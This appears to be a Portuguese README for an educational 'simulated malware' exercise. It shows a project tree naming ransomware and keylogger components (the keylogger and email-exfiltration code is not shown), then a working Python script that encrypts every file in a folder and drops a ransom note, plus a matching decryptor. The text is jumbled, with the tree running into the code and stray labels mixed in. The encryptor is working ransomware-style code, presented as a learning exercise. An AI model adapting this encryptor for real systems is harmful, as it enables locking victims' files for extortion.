# Desafio
Keylogger
/malware-simulado-python
│
├── ransomware/
│   ├── encrypt.py
│   ├── decrypt.py
│   ├── arquivos_teste/
│   │      ├── arquivo1.txt
│   │      ├── arquivo2.docx
│   │      └── ...
│   └── ransom_note.txt
│
├── keylogger/
│   ├── keylogger.py
│   ├── output.txt
│   └── envio_email.py
│
├── images/
│   ├── print1.png
│   ├── print2.png
│   └── ...
│
└──from cryptography.fernet import Fernet
import os

# Gera uma chave e salva no sistema
def gerar_chave():
    chave = Fernet.generate_key()
    with open("key.key", "wb") as key_file:
        key_file.write(chave)

def carregar_chave():
    return open("key.key", "rb").read()

def criptografar_arquivos():
    pasta = "arquivos_teste"
    chave = carregar_chave()
    f = Fernet(chave)

    for arquivo in os.listdir(pasta):
        caminho = os.path.join(pasta, arquivo)
        with open(caminho, "rb") as file:
            conteudo = file.read()
        conteudo_crypto = f.encrypt(conteudo)
        with open(caminho, "wb") as file:
            file.write(conteudo_crypto)

if __name__ == "__main__":
    gerar_chave()
    criptografar_arquivos()

    with open("ransom_note.txt", "w") as note:
        note.write(
            "Seus arquivos foram criptografados!\n"
            "Como isso é apenas um teste educacional, use o script de descriptografia.\n"
        )

    print("Arquivos criptografados com sucesso.")

 
 
 
 Descriptografar

 from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("key.key", "rb").read()

def descriptografar():
    pasta = "arquivos_teste"
    chave = carregar_chave()
    f = Fernet(chave)

    for arquivo in os.listdir(pasta):
        caminho = os.path.join(pasta, arquivo)
        with open(caminho, "rb") as file:
            conteudo = file.read()
        conteudo_decrypt = f.decrypt(conteudo)
        with open(caminho, "wb") as file:
            file.write(conteudo_decrypt)

if __name__ == "__main__":
    descriptografar()
    print("Arquivos restaurados!")

 
 
 
 
 
 
 README.md
